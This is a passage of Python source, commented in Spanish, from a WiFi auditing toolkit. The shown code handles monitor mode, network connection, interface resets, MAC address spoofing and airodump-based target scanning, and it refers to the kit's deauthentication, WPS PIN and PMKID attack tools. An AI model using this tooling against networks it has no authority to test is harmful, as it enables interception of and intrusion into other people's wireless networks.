        subprocess.run([airmon, "stop", interfaz], capture_output=True,
                       timeout=90, check=False)
    if _modo_interfaz(interfaz) == "monitor":
        ip = shutil.which("ip")
        iw = shutil.which("iw")
        subprocess.run([ip, "link", "set", interfaz, "down"], check=False, timeout=10)
        subprocess.run([iw, "dev", interfaz, "set", "type", "managed"],
                       capture_output=True, timeout=10, check=False)
        subprocess.run([ip, "link", "set", interfaz, "up"], check=False, timeout=10)
    base = interfaz
    if interfaz.endswith("mon"):
        # la base gestionada solo es la interfaz sin el sufijo «mon» si esa
        # base existe de verdad como WiFi (una gestionada legítima llamada
        # p. ej. «mimon» no debe confundirse con «mi»)
        candidato = interfaz[:-3]
        if candidato in _interfaces_wifi():
            base = candidato
    nmcli = shutil.which("nmcli")
    if nmcli:
        # airmon-ng check kill se llevó NetworkManager por delante: si está
        # muerto, resucítalo antes de reconectar la interfaz base.
        nm = subprocess.run(["systemctl", "is-active", "NetworkManager"],
                            capture_output=True, text=True, timeout=10, check=False)
        if nm.stdout.strip() != "active":
            subprocess.run(["systemctl", "start", "NetworkManager"],
                           capture_output=True, timeout=30, check=False)
        subprocess.run([nmcli, "device", "connect", base], capture_output=True,
                       timeout=15, check=False)
        recon = t('wifi.desactivar_monitor.nm_requested', 'se ha pedido a NetworkManager que la reconecte')
    elif _reconectar_wpa(base):
        recon = (t('wifi.desactivar_monitor.reassociated', "wpa_supplicant ha reasociado la red guardada (sin 'nmcli')"))
    else:
        recon = (t('wifi.desactivar_monitor.reconnection_unavailable', "sin 'nmcli' ni 'wpa_cli' NO se ha podido pedir la reconexión"))
    return base, recon


def wifi_monitor(interfaz, accion, forzar=False, seco=False):
    """Activa o desactiva el modo monitor de una interfaz WiFi propia.

    No ataca nada: es el equivalente a `airmon-ng start/stop`, necesario
    antes de usar wifi-wps-scan, wifi-wps-pin, wifi-pmkid o wifi-deauth.
    Poner en modo monitor la interfaz que te da internet o SSH te
    desconecta; por eso se niega sobre la interfaz de la ruta por defecto
    salvo que confirmes con --forzar.
    """
    if not IFACE.fullmatch(interfaz):
        raise ValueError((t('wifi.wifi_monitor.invalid_interface', 'interfaz inválida')))
    if accion not in ("activar", "desactivar"):
        raise ValueError((t('wifi.wifi_monitor.invalid_action', "--accion debe ser 'activar' o 'desactivar'")))
    if interfaz not in _interfaces_wifi() and _modo_interfaz(interfaz) != "monitor":
        raise ValueError((t('wifi.wifi_monitor.not_wifi', "'{value}' no aparece como interfaz WiFi en /sys/class/net (usa --listar para ver las disponibles)", value=interfaz)))
    predeterminada = _interfaz_predeterminada()
    riesgo = accion == "activar" and interfaz == predeterminada
    if riesgo and not forzar:
        raise ValueError((t('wifi.wifi_monitor.default_route_warning', "'{value}' es la interfaz con la ruta por defecto (probablemente tu conexión a internet o la que sostiene esta sesión). Activar modo monitor la desconectará. Usa otra interfaz/adaptador, o repite con --forzar si de verdad quieres desconectarla", value=interfaz)))
    if seco:
        aviso_riesgo = (' ' + t('wifi.wifi_monitor.disconnect_warning', '(¡desconectará tu conexión actual!)')) if riesgo else ""
        print(('Plan: ' + t('wifi.wifi_monitor.plan', '{value} modo monitor en {detail}{extra}', value=(t('wifi.wifi_monitor.enable_action', 'activar') if accion == "activar" else t('wifi.wifi_monitor.disable_action', 'desactivar')), detail=interfaz, extra=aviso_riesgo)))
        return 0
    if os.geteuid() != 0:
        raise ValueError((t('wifi.wifi_monitor.root_required', 'requiere sudo')))
    if accion == "activar":
        monitor = activar_monitor(interfaz, forzar)
        _evento(f"monitor ACTIVADO: {interfaz} → {monitor}")
        # línea máquina-legible (estilo ARTEFACTO=): el ciclo diferido del
        # bash necesita el nombre REAL de la monitora, que decide airmon-ng
        print(f"MONITOR={monitor}")
        print((t('wifi.wifi_monitor.monitor_ready', '{value} en modo monitor. Úsala tal cual en wifi-escanear/wifi-wps-scan/wifi-wps-pin/wifi-pmkid/wifi-deauth/wifi-wpsplinter; cuando termines, desactívala con --tipo monitor --interfaz {detail} --accion desactivar', value=monitor, detail=monitor)))
        return 0
    base, recon = desactivar_monitor(interfaz)
    # no afirmar éxito a ciegas: verificar el modo final de la base Y que la
    # interfaz original no siga en monitor (con airmon-ng la monitora
    # <base>mon desaparece; si persiste, la restauración es falsa aunque
    # exista otra gestionada con el nombre recortado)
    modo = _modo_interfaz(base)
    modo_orig = modo if interfaz == base else _modo_interfaz(interfaz)
    if modo == "monitor" or modo_orig == "monitor":
        sigue = base if modo == "monitor" else interfaz
        print((t('wifi.wifi_monitor.restore_incomplete', 'AVISO: {value} sigue en modo monitor: la restauración NO se completó; reintenta --accion desactivar o usa wifi-reset', value=sigue)))
        return 3
    if modo == "managed":
        print((t('wifi.wifi_monitor.monitor_disabled', 'Modo monitor desactivado: {value} vuelve a gestionada y {detail}; si aun así no tienes red, reconéctate a mano (nmcli device connect {extra} o wpa_cli -i {context} reassociate)', value=base, detail=recon, extra=base, context=base)))
        return 0
    # ni monitor ni gestionada confirmada (iw ausente, interfaz desaparecida
    # o consulta fallida): restauración NO verificada → inconcluyente
    print((t('wifi.wifi_monitor.final_mode_unknown', "Modo monitor desactivado, pero no se puede confirmar el modo final de {value} (falta 'iw' o la interfaz ha cambiado de nombre): {detail} SIN verificar; si no hay red, reconéctate a mano (nmcli device connect {extra} o wpa_cli -i {context} reassociate)", value=base, detail=recon, extra=base, context=base)))
    return 3


def _conectar_wpa(ssid, clave, interfaz, espera):
    """Conectar por wpa_supplicant pelado (imágenes sin NetworkManager):
    red temporal con wpa_cli network add + select_network (desconecta las
    demás), esperar COMPLETED con el SSID y empujar DHCP. No persiste tras
    reinicio (no se toca netplan/NM): el guion .sh grabado es la vía de
    reconexión. Mismos códigos que wifi_connect: 0 conectado, 1 no, 3 sin
    respuesta."""
    wpa_cli = shutil.which("wpa_cli")
    if not wpa_cli:
        raise ValueError((t('wifi.conectar_wpa.missing_tools', "falta 'nmcli' (paquete network-manager) y tampoco 'wpa_cli' (paquete wpasupplicant)")))
    # sintaxis clásica (add_network/set_network/select_network): el
    # subcomando «network add» es moderno y los wpa_cli viejos (las placas
    # del banco) responden «Unknown command 'network'»
    try:
        alta = subprocess.run([wpa_cli, "-i", interfaz, "add_network"],
                              capture_output=True, text=True, timeout=15,
                              check=False)
    except subprocess.TimeoutExpired:
        _evento(f"wifi-conectar {ssid!r}: wpa_cli sin respuesta")
        print((t('wifi.conectar_wpa.supplicant_unresponsive', 'wpa_supplicant no responde por el socket de {value}; prueba el guion grabado o wifi-reset', value=interfaz)))
        return 3
    if alta.returncode != 0 or not (alta.stdout or "").strip().isdigit():
        detalle = (alta.stderr or alta.stdout or "").strip().splitlines()
        _evento(f"wifi-conectar {ssid!r}: wpa_cli add_network "
                f"rc={alta.returncode} "
                f"{(detalle[0] if detalle else 'sin detalle')[:80]}")
        print((t('wifi.conectar_wpa.network_rejected', 'wpa_cli rechazó la red:') + ' ')
              + (detalle[0] if detalle else (t('wifi.conectar_wpa.no_detail', 'sin detalle')))
              + (' ' + t('wifi.conectar_wpa.supplicant_hint', '(¿hay wpa_supplicant activo en {value}?)', value=interfaz)))
        return 1
    red = (alta.stdout or "").strip()
    for campo, valor in (("ssid", f'"{ssid}"'), ("psk", f'"{clave}"'),
                         ("key_mgmt", "WPA-PSK")):
        try:
            subprocess.run([wpa_cli, "-i", interfaz, "set_network", red, campo,
                            valor], capture_output=True, timeout=15, check=False)
        except subprocess.TimeoutExpired:
            # TimeoutExpired contiene argv, incluida la PSK: nunca propagarlo.
            print(t('wifi.conectar_wpa.supplicant_unresponsive', 'wpa_supplicant no responde por el socket de {value}; prueba el guion grabado o wifi-reset', value=interfaz))
            return 3
    # OJO: NO hacer reconfigure aquí — recarga el fichero de conf y
    # DESCARTA la red añadida en runtime (select_network respondería FAIL)
    r = subprocess.run([wpa_cli, "-i", interfaz, "select_network", red],
                       capture_output=True, text=True, timeout=15,
                       check=False)
    _evento(f"wifi-conectar {ssid!r}: wpa_cli red {red} select_network "
            f"rc={r.returncode} salida={(r.stdout or '').strip()[:40]!r}")
    fin = time.time() + int(espera)
    while time.time() < fin:
        time.sleep(2)
        est = subprocess.run([wpa_cli, "-i", interfaz, "status"],
                             capture_output=True, text=True, timeout=15,
                             check=False)
        campos = dict(l.split("=", 1) for l in (est.stdout or "").splitlines()
                      if "=" in l)
        if campos.get("wpa_state") == "COMPLETED" and \
                campos.get("ssid", "").strip('"') == ssid:
            _empujar_dhcp(interfaz)
            _evento(f"wifi-conectar {ssid!r}: OK por wpa_supplicant "
                    f"(red {red})")
            print((t('wifi.conectar_wpa.connected', 'conectado a «{value}» por {detail} (wpa_supplicant, red temporal {extra}; no persiste tras reinicio — usa el guion grabado o wifi-conectar de nuevo)', value=ssid, detail=interfaz, extra=red)))
            return 0
    _evento(f"wifi-conectar {ssid!r}: sin COMPLETED tras {int(espera)} s")
    print((t('wifi.conectar_wpa.connection_timeout', 'no conectado a «{value}» tras {detail} s (revisa contraseña, señal o si la red es WPA2-PSK)', value=ssid, detail=int(espera))))
    return 1



def _texto_echo_script(texto):
    """Quote owned UI text for a generated shell echo, without secret data."""
    texto = (texto.replace("\\", "\\\\").replace('"', '\\"')
             .replace("`", "\\`").replace("$", "\\$"))
    return texto.replace("__KIT_SCRIPT_SSID__", "$SSID").replace(
        "__KIT_SCRIPT_IFACE__", "$IFACE")

def wifi_connect(ssid, clave, interfaz=None, script=None, espera=25,
                 seco=False):
    """Conecta a una red WiFi por NetworkManager y graba un guion .sh (modo
    700, contraseña en claro) para reconectar a mano. El guion se escribe
    ANTES de conectar: si la sesión SSH cae al cambiar de red, el guion ya
    está en disco y la reconexión es tan fácil como ejecutarlo (o dejar que
    NetworkManager reconecte solo: el perfil queda guardado).
    """
    if not ssid:
        raise ValueError((t('wifi.wifi_connect.missing_ssid', 'falta --ssid')))
    if not 5 <= int(espera) <= 300:
        raise ValueError((t('wifi.wifi_connect.invalid_wait', '--espera debe estar entre 5 y 300 segundos')))
    if interfaz and not IFACE.fullmatch(interfaz):
        raise ValueError((t('wifi.wifi_connect.invalid_interface', 'interfaz inválida')))
    if not interfaz:
        disponibles = _interfaces_wifi()
        if not disponibles:
            if not seco:
                raise ValueError((t('wifi.wifi_connect.no_interfaces', 'no hay ninguna interfaz WiFi en /sys/class/net')))
            interfaz = (t('wifi.wifi_connect.default_wifi', '(la WiFi por defecto)'))
        else:
            predeterminada = _interfaz_predeterminada()
            interfaz = (predeterminada if predeterminada in disponibles
                        else disponibles[0])
    if interfaz != (t('wifi.wifi_connect.default_wifi', '(la WiFi por defecto)')) and \
            _modo_interfaz(interfaz) == "monitor":
        raise ValueError((t('wifi.wifi_connect.monitor_active', "'{value}' está en modo monitor; primero wifi-monitor --accion desactivar", value=interfaz)))
    destino = Path(script) if script else _home_usuario() / (
        "wifi-" + re.sub(r"[^A-Za-z0-9._-]", "_", ssid) + ".sh")
    if seco:
        print(('Plan: ' + t('wifi.wifi_connect.plan', 'conectar {value} a «{detail}» por nmcli (o wpa_cli si no hay NetworkManager) y grabar el guion de reconexión en {extra}', value=interfaz, detail=ssid, extra=destino)))
        return 0
    nmcli = shutil.which("nmcli")
    if not nmcli and not shutil.which("wpa_cli"):
        raise ValueError((t('wifi.wifi_connect.missing_tools', 'falta nmcli (paquete network-manager) y tampoco existe wpa_cli (paquete wpasupplicant)')))
    if os.geteuid() != 0:
        raise ValueError((t('wifi.wifi_connect.root_required', 'requiere sudo')))
    if clave is None:
        if not sys.stdin.isatty():
            raise ValueError((t('wifi.wifi_connect.missing_password', 'falta --pass (o lánzalo en una terminal para escribirla sin eco)')))
        clave = getpass.getpass((t('wifi.wifi_connect.password_prompt', 'Contraseña WiFi:') + ' '))
        if not clave:
            raise ValueError((t('wifi.wifi_connect.empty_password', 'la contraseña no puede estar vacía')))
    # 1) el guion va primero: si cambiar de red tumba esta sesión, ya queda
    #    grabado (contraseña en claro: modo 700 y propiedad del usuario)
    guion = (
        "#!/usr/bin/env bash\n"
        f"# Reconectar a «{ssid}» por {interfaz} — generado por "
        "kit-auditoria-claves\n"
        "# Contiene la contraseña en claro: mantén el modo 700.\n"
        "set -u\n"
        f"IFACE={shlex.quote(interfaz)}; SSID={shlex.quote(ssid)}; "
        f"PASS={shlex.quote(clave)}\n"
        "if nmcli=$(command -v nmcli); then\n"
        "  nmcli device wifi connect \"$SSID\" password \"$PASS\" "
        "ifname \"$IFACE\" || true\n"
        "elif wpa_cli=$(command -v wpa_cli); then\n"
        "  Q='\"'\n"
        "  red=$($wpa_cli -i \"$IFACE\" add_network) || true\n"
        "  case \"$red\" in (*[!0-9]*|'') red=;; esac\n"
        "  [ -n \"$red\" ] || { echo " + shlex.quote(t('wifi.reconnection_script.missing_supplicant', 'falta wpa_supplicant activo en ')) + " "
        "\"$IFACE\" >&2; exit 2; }\n"
        "  $wpa_cli -i \"$IFACE\" set_network \"$red\" ssid \"$Q$SSID$Q\"\n"
        "  $wpa_cli -i \"$IFACE\" set_network \"$red\" psk \"$Q$PASS$Q\"\n"
        "  $wpa_cli -i \"$IFACE\" set_network \"$red\" key_mgmt WPA-PSK\n"
        "  $wpa_cli -i \"$IFACE\" select_network \"$red\"\n"
        "else\n"
        "  echo " + shlex.quote(t('wifi.reconnection_script.missing_tools', 'falta nmcli y wpa_cli')) + " >&2; exit 2\n"
        "fi\n"
        f"for i in $(seq 1 {int(espera)}); do\n"
        "  if [ -n \"${nmcli:-}\" ]; then\n"
        "    perfil=$(nmcli -t -f GENERAL.CONNECTION dev show "
        "\"$IFACE\" 2>/dev/null | cut -d: -f2-)\n"
        "    case \"$perfil\" in\n"
        "      \"$SSID\"*|*\"$SSID\"*)\n"
        "        echo \"" + _texto_echo_script(t('wifi.reconnection_script.connected', 'conectado a {ssid} por {interface}', ssid='__KIT_SCRIPT_SSID__', interface='__KIT_SCRIPT_IFACE__')) + "\"; exit 0;;\n"
        "    esac\n"
        "  else\n"
        "    $wpa_cli -i \"$IFACE\" status 2>/dev/null | "
        "grep -q \"^ssid=$SSID\\$\" && \\\n"
        "      $wpa_cli -i \"$IFACE\" status | grep -q "
        "\"^wpa_state=COMPLETED$\" && \\\n"
        "      { echo \"" + _texto_echo_script(t('wifi.reconnection_script.connected', 'conectado a {ssid} por {interface}', ssid='__KIT_SCRIPT_SSID__', interface='__KIT_SCRIPT_IFACE__')) + "\"; exit 0; }\n"
        "  fi\n"
        "  sleep 1\n"
        "done\n"
        "echo \"" + _texto_echo_script(t('wifi.reconnection_script.timeout', 'no conectado a {ssid} tras {seconds} s', ssid='__KIT_SCRIPT_SSID__', seconds=int(espera))) + "\" >&2\n"
        "exit 1\n"
    )
    destino.write_text(guion)
    os.chmod(destino, 0o700)
    usuario = os.environ.get("SUDO_USER")
    if os.geteuid() == 0 and usuario:
        try:
            pw = pwd.getpwnam(usuario)
            os.chown(destino, pw.pw_uid, pw.pw_gid)
        except KeyError:
            pass
    # 2) conectar
    if interfaz == _interfaz_predeterminada():
        print(('[!] ' + t('wifi.wifi_connect.session_warning', 'tu sesión probablemente vive por esta interfaz: al conectar a la red nueva SSH caerá si cambia la IP; reconéctate al volver — el guion ya está grabado en {value}', value=destino)))
    _evento(f"wifi-conectar ssid={ssid!r} por {interfaz} (guion {destino})")
    if not nmcli:
        # imagen ligera sin NetworkManager: wpa_supplicant pelado
        return _conectar_wpa(ssid, clave, interfaz, espera)
    try:
        proceso = subprocess.run(
            [nmcli, "device", "wifi", "connect", ssid, "password", clave,
             "ifname", interfaz],
            capture_output=True, text=True, timeout=int(espera) + 20,
            check=False)
    except subprocess.TimeoutExpired:
        _evento(f"wifi-conectar {ssid!r}: nmcli sin respuesta "
                f"({int(espera) + 20} s)")
        print((t('wifi.wifi_connect.nmcli_timeout', 'nmcli no respondió en {value} s; prueba el guion {detail} o wifi-reset', value=int(espera) + 20, detail=destino)))
        return 3
    if proceso.returncode != 0:
        detalle = (proceso.stderr or proceso.stdout).strip().splitlines()
        _evento(f"wifi-conectar {ssid!r}: nmcli rc={proceso.returncode} "
                f"{(detalle[0] if detalle else 'sin detalle')[:80]}")
        print((t('wifi.wifi_connect.connection_rejected', 'nmcli rechazó la conexión:') + ' ')
              + (detalle[0] if detalle else (t('wifi.wifi_connect.no_detail', 'sin detalle'))))
        print((t('wifi.wifi_connect.script_saved', 'el guion queda igualmente en {value}', value=destino)))
        return 1
    # 3) verificar: el perfil activo de la interfaz debe ser de esa red
    perfil = ""
    try:
        dev = subprocess.run(
            [nmcli, "-t", "-f", "GENERAL.CONNECTION", "device", "show",
             interfaz], capture_output=True, text=True, timeout=15,
            check=False).stdout
        perfil = dev.split(":", 1)[-1].strip() if ":" in dev else ""
    except subprocess.TimeoutExpired:
        pass
    if perfil and perfil != "--" and (perfil.startswith(ssid)
                                      or ssid in perfil):
        _evento(f"wifi-conectar {ssid!r}: OK (perfil {perfil!r} por {interfaz})")
        print((t('wifi.wifi_connect.connected', 'conectado a «{value}» por {detail}; guion de reconexión: {extra}', value=ssid, detail=interfaz, extra=destino)))
        return 0
    _evento(f"wifi-conectar {ssid!r}: nmcli aceptó pero perfil activo "
            f"{perfil!r} != {ssid!r}")
    print((t('wifi.wifi_connect.wrong_profile', 'nmcli aceptó pero el perfil activo de {value} es «{detail}», no «{extra}»; revisa la señal o ejecuta {context}', value=interfaz, detail=perfil or t('wifi.wifi_connect.no_profile', 'ninguno'), extra=ssid, context=destino)))
    return 1


def wifi_reset(interfaz=None, con_driver=False, seco=False):
    """Reinicia el estado de la interfaz WiFi: link down/up + reconexión de
    NetworkManager y, con --con-driver, rebind completo del driver PCI (el
    «apagar y encender» para tarjetas mt7925 colgadas que no responden a
    un simple down/up). No toca el modo monitor: si la interfaz está en
    monitor, desactívalo antes con wifi-monitor --accion desactivar.
    """
    if interfaz and not IFACE.fullmatch(interfaz):
        raise ValueError((t('wifi.wifi_reset.invalid_interface', 'interfaz inválida')))
    if not interfaz:
        disponibles = _interfaces_wifi()
        if not disponibles:
            raise ValueError((t('wifi.wifi_reset.no_interfaces', 'no hay ninguna interfaz WiFi en /sys/class/net')))
        predeterminada = _interfaz_predeterminada()
        interfaz = (predeterminada if predeterminada in disponibles
                    else disponibles[0])
    if _modo_interfaz(interfaz) == "monitor":
        raise ValueError((t('wifi.wifi_reset.monitor_active', "'{value}' está en modo monitor; primero wifi-monitor --accion desactivar", value=interfaz)))
    if seco:
        print(('Plan: ' + t('wifi.wifi_reset.plan', 'reiniciar {value} (ip link down/up + reconexión NetworkManager)', value=interfaz))
              + ((' ' + t('wifi.wifi_reset.rebind_suffix', '+ rebind del driver PCI')) if con_driver else ""))
        return 0
    if os.geteuid() != 0:
        raise ValueError((t('wifi.wifi_reset.root_required', 'requiere sudo')))
    ip = shutil.which("ip")
    if not ip:
        raise ValueError((t('wifi.wifi_reset.missing_ip', 'falta la utilidad ip (iproute2)')))
    driver = None
    dispositivo = None
    nombre_fisico = ""
    if con_driver:
        dispositivo = Path(f"/sys/class/net/{interfaz}/device")
        if not dispositivo.is_dir():
            raise ValueError((t('wifi.wifi_reset.virtual_interface', '{value} no es un dispositivo físico (¿interfaz virtual?)', value=interfaz)))
        enlace = dispositivo / "driver"
        if not enlace.is_dir():
            raise ValueError((t('wifi.wifi_reset.no_pci_driver', '{value} no tiene driver PCI asociado', value=interfaz)))
        driver = enlace.resolve()
        nombre_fisico = dispositivo.resolve().name
    if driver:
        (driver / "unbind").write_text(nombre_fisico)
        time.sleep(2)
        (driver / "bind").write_text(nombre_fisico)
        for _ in range(15):
            if Path(f"/sys/class/net/{interfaz}").is_dir():
                break
            time.sleep(1)
        else:
            print((t('wifi.wifi_reset.rebind_warning', 'AVISO: el rebind del driver no devolvió {value} en 15 s; puede que el kernel la regenere con otro nombre (mira --listar)', value=interfaz)))
            return 1
    subprocess.run([ip, "link", "set", interfaz, "down"], check=False,
                   capture_output=True, timeout=15)
    time.sleep(2)
    subprocess.run([ip, "link", "set", interfaz, "up"], check=False,
                   capture_output=True, timeout=15)
    nmcli = shutil.which("nmcli")
    if nmcli:
        nm = subprocess.run(["systemctl", "is-active", "NetworkManager"],
                            capture_output=True, text=True, timeout=10,
                            check=False)
        if nm.stdout.strip() != "active":
            subprocess.run(["systemctl", "start", "NetworkManager"],
                           capture_output=True, timeout=30, check=False)
            time.sleep(2)
        subprocess.run([nmcli, "device", "connect", interfaz],
                       capture_output=True, timeout=20, check=False)
    estado = ""
    ruta_estado = Path(f"/sys/class/net/{interfaz}/operstate")
    if ruta_estado.is_file():
        estado = ruta_estado.read_text().strip()
    print((t('wifi.wifi_reset.reset_done', '{value} reiniciada (estado del link: {detail})', value=interfaz, detail=estado or t('wifi.wifi_reset.unknown_state', 'desconocido'))))
    if nmcli:
        info = subprocess.run([nmcli, "-t", "-f", "GENERAL.STATE,GENERAL"
                               "-CONNECTIONS.AVAILABLE-CONNECTION-PATH",
                               "device", "show", interfaz],
                              capture_output=True, text=True, timeout=10,
                              check=False)
        for linea in info.stdout.splitlines():
            if "AVAILABLE-CONNECTION-PATH" in linea and linea.split(":")[-1]:
                print((t('wifi.wifi_reset.reconnecting', 'reconectando a los perfiles guardados de la interfaz')))
                break
    if estado in ("up", "lowerlayerdown"):
        return 0
    return 1


MAC_RE = re.compile(r"(?:[0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}\Z")


def wifi_mac(interfaz=None, mac=None, restaurar=False, seco=False):
    """Cambia la MAC de la interfaz WiFi (spoof para privacidad o para
    pruebas) o la restaura a la de fábrica (--restaurar, vía ethtool -P).
    Con --mac random genera una localmente administrada (bit 0x02).
    """
    if interfaz and not IFACE.fullmatch(interfaz):
        raise ValueError((t('wifi.wifi_mac.invalid_interface', 'interfaz inválida')))
    if not interfaz:
        disponibles = _interfaces_wifi()
        if not disponibles:
            raise ValueError((t('wifi.wifi_mac.no_interfaces', 'no hay ninguna interfaz WiFi en /sys/class/net')))
        predeterminada = _interfaz_predeterminada()
        interfaz = (predeterminada if predeterminada in disponibles
                    else disponibles[0])
    if _modo_interfaz(interfaz) == "monitor":
        raise ValueError((t('wifi.wifi_mac.monitor_active', "'{value}' está en modo monitor; primero wifi-monitor --accion desactivar", value=interfaz)))
    if restaurar:
        objetivo = (t('wifi.wifi_mac.permanent_mac', 'la permanente de fábrica (ethtool -P)'))
    elif mac in (None, "", "random"):
        semilla = bytearray(secrets.token_bytes(6))
        semilla[0] = (semilla[0] & 0xFC) | 0x02
        objetivo = ":".join(f"{b:02x}" for b in semilla)
    elif MAC_RE.match(mac):
        objetivo = mac.lower()
    else:
        raise ValueError((t('wifi.wifi_mac.invalid_mac', "--mac debe ser AA:BB:CC:DD:EE:FF, 'random' o usar --restaurar")))
    if seco:
        print(('Plan: ' + t('wifi.wifi_mac.plan', 'fijar MAC de {value} a {detail} (NM suelto si existe + link down + ip link set address + up + reconexión NM o wpa_cli)', value=interfaz, detail=objetivo)))
        return 0
    if os.geteuid() != 0:
        raise ValueError((t('wifi.wifi_mac.root_required', 'requiere sudo')))
    if restaurar:
        objetivo = ""
        ethtool = shutil.which("ethtool")
        if ethtool:
            salida = subprocess.run([ethtool, "-P", interfaz],
                                    capture_output=True, text=True,
                                    timeout=10, check=False)
            objetivo = (salida.stdout.split(":")[-1].strip().lower()
                        if salida.returncode == 0 else "")
        if not MAC_RE.match(objetivo or ""):
            # plan B: ip link ya imprime «permaddr» cuando el driver lo
            # expone (ethtool puede no estar instalado)
            salida = subprocess.run([shutil.which("ip") or "ip",
                                     "link", "show", interfaz],
                                    capture_output=True, text=True,
                                    timeout=10, check=False)
            desde = re.search(r"permaddr\s+([0-9a-f:]{17})", salida.stdout)
            objetivo = desde.group(1) if desde else ""
        if not MAC_RE.match(objetivo or ""):
            raise ValueError((t('wifi.wifi_mac.permanent_mac_unknown', 'ni ethtool -P ni «permaddr» de ip link devolvieron la MAC permanente (¿interfaz virtual? prueba --mac explícita)')))
    ip = shutil.which("ip")
    nmcli = shutil.which("nmcli")
    actual = Path(f"/sys/class/net/{interfaz}/address").read_text().strip()
    _evento(f"wifi-mac {interfaz}: {actual} → {objetivo}")
    # radios con firmware notoriamente frágil al cambio de MAC en runtime
    # (XR819 de la Orange Pi Zero: el enlace muere hasta nuevo arranque,
    # con o sin supplicant, por down/up y con la unidad parada). Avisar
    # antes, no prometer reconexión imposible.
    try:
        driver = Path(f"/sys/class/net/{interfaz}/device/driver").resolve().name
    except OSError:
        driver = ""
    if driver == "xradio_wlan":
        _evento(f"wifi-mac {interfaz}: driver xradio_wlan (XR819) — cambio "
                "de MAC conocido por tumbar la radio hasta reinicio")
        print(('[!] ' + t('wifi.wifi_mac.driver_warning', 'driver xradio_wlan (XR819): en el banco de pruebas TODOS los cambios de MAC en runtime aislaron la placa hasta reinicio físico, con supplicant vivo, parado o interfaz down. El kit intentará reconectar y el diario dejará fe, pero da por hecho que hará falta un reinicio (la MAC original vuelve sola al arrancar).')))
    with open(os.devnull, "wb") as nada:
        if nmcli:
            subprocess.run([nmcli, "device", "set", interfaz, "managed",
                            "off"], stdout=nada, stderr=nada, timeout=15,
                           check=False)
            time.sleep(2)  # NM debe soltar el nl80211 antes del down
        wpa = shutil.which("wpa_cli")
        if wpa:
            # cambiar la MAC con la asociación viva revienta el firmware de
            # ciertas radios (XR819 de la Orange Pi Zero: la placa queda
            # aislada hasta reinicio físico): desconectar y deshabilitar el
            # supplicant ORDENADAMENTE antes de tocar la MAC
            for orden in ("disconnect", "disable"):
                subprocess.run([wpa, "-i", interfaz, orden], stdout=nada,
                               stderr=nada, timeout=15, check=False)
            _evento(f"wifi-mac {interfaz}: supplicant desconectado y "
                    "deshabilitado antes del cambio")
        # última hipótesis en radios que entran en pánico con el cambio de
        # MAC (XR819): hacerlo con el supplicant PARADO, radio totalmente
        # ociosa; la cadena de reconexión reará la unidad después
        systemctl = shutil.which("systemctl")
        if systemctl:
            for unidad in _unidades_supplicant(interfaz):
                subprocess.run([systemctl, "stop", unidad], stdout=nada,
                               stderr=nada, timeout=30, check=False)
                _evento(f"wifi-mac {interfaz}: detenido {unidad} antes del "
                        "cambio (radio ociosa)")
        subprocess.run([ip, "link", "set", interfaz, "down"], stdout=nada,
                       stderr=nada, timeout=15, check=False)
        cambio = subprocess.run([ip, "link", "set", interfaz, "address",
                                 objetivo], stdout=nada, stderr=nada,
                                timeout=15, check=False)
        subprocess.run([ip, "link", "set", interfaz, "up"], stdout=nada,
                       stderr=nada, timeout=15, check=False)
        if nmcli:
            subprocess.run([nmcli, "device", "set", interfaz, "managed",
                            "on"], stdout=nada, stderr=nada, timeout=15,
                           check=False)
            subprocess.run([nmcli, "device", "connect", interfaz],
                           stdout=nada, stderr=nada, timeout=20, check=False)
            recon = (t('wifi.wifi_mac.nm_reconnecting', 'NM reconecta con los perfiles guardados'))
        elif _reconectar_wpa(interfaz):
            recon = ((t('wifi.wifi_mac.supplicant_reconnected', "wpa_supplicant reasociado con las redes guardadas (sin 'nmcli'); si no vuelve la IP, fuerza DHCP: dhcpcd -n {value} o dhclient -1 {detail}", value=interfaz, detail=interfaz)))
        else:
            recon = ((t('wifi.wifi_mac.manual_reconnect', "sin 'nmcli' ni 'wpa_cli' la red NO se reconectará sola: wpa_cli -i {value} reassociate a mano", value=interfaz)))
    if cambio.returncode != 0:
        raise ValueError((t('wifi.wifi_mac.mac_rejected', 'ip link set address falló (¿MAC rechazada por el driver?) para {value}', value=objetivo)))
    print((t('wifi.wifi_mac.mac_changed', 'MAC de {value}: {detail} → {extra}', value=interfaz, detail=actual, extra=objetivo)))
    print((t('wifi.wifi_mac.mac_filter_warning', '{value}; si la red filtra por MAC (Filtrado MAC del router), el cambio cortará la conexión hasta que la añadas a la lista o restaures con --restaurar', value=recon)))
    return 0


def _ap_del_csv(csv_path):
    """APs del CSV de airodump: [(bssid, canal, essid, potencia)], sin duplicados."""
    from wifi_capture_utils import normalizar_mac
    vistos = {}
    with Path(csv_path).open(newline="", encoding="utf-8", errors="replace") as archivo:
        import csv as _csv
        for fila in _csv.reader(archivo):
            if not fila:
                continue
            primero = fila[0].strip()
            if primero == "Station MAC":
                break
            if primero == "BSSID" or len(fila) < 14:
                continue
            try:
                mac = normalizar_mac(primero)
                canal = int(fila[3].strip())
                potencia = int(fila[8].strip())
            except ValueError:
                continue
            if not 1 <= canal <= 233:
                continue
            nombre = fila[13].strip() or (t('wifi.ap_del_csv.hidden_ssid', '(oculta)'))
            if mac not in vistos or potencia > vistos[mac][3]:
                vistos[mac] = (mac, canal, nombre, potencia)
    return sorted(vistos.values(), key=lambda ap: -ap[3])


def _dir_listas():
    # espejo python de mon_diferido_dir(): donde viven los logs de escaneo
    # legibles por la opción «usar la última lista guardada»
    base = os.environ.get("AUDITORIA_DIR") or os.environ.get("AUDITOR_LOGS")
    if base:
        return Path(base) / "monitor_diferido"
    if os.geteuid() == 0 and os.environ.get("SUDO_USER"):
        try:
            return (Path(pwd.getpwnam(os.environ["SUDO_USER"]).pw_dir)
                    / "auditoria_logs" / "monitor_diferido")
        except KeyError:
            pass
    return _home_usuario() / "auditoria_logs" / "monitor_diferido"


def wifi_escanear(interfaz, banda="abg", segundos=20, forzar=False, seco=False,
                  guardar_en=None):
    """Escanea el entorno y lista objetivos numerados para elegir uno.

    Si la interfaz no está en modo monitor la activa (con --forzar si es la
    de tu ruta por defecto) y DEJA el modo monitor activo al terminar: sólo
    wifi-monitor --accion desactivar lo quita. Imprime una línea
    `MONITOR <interfaz>` y luego `AP <n> <BSSID> <canal> <potencia> <ESSID>`
    por cada red vista, en orden de señal.

    La lista se vuelca a disco desde el segundo 0, al ver cada AP nuevo
    (≈1 s de pérdida máxima) y como tarde cada 10 s, y también al recibir
    Ctrl+C/SIGTERM/SIGHUP (se interrumpe el escaneo y se guarda lo visto
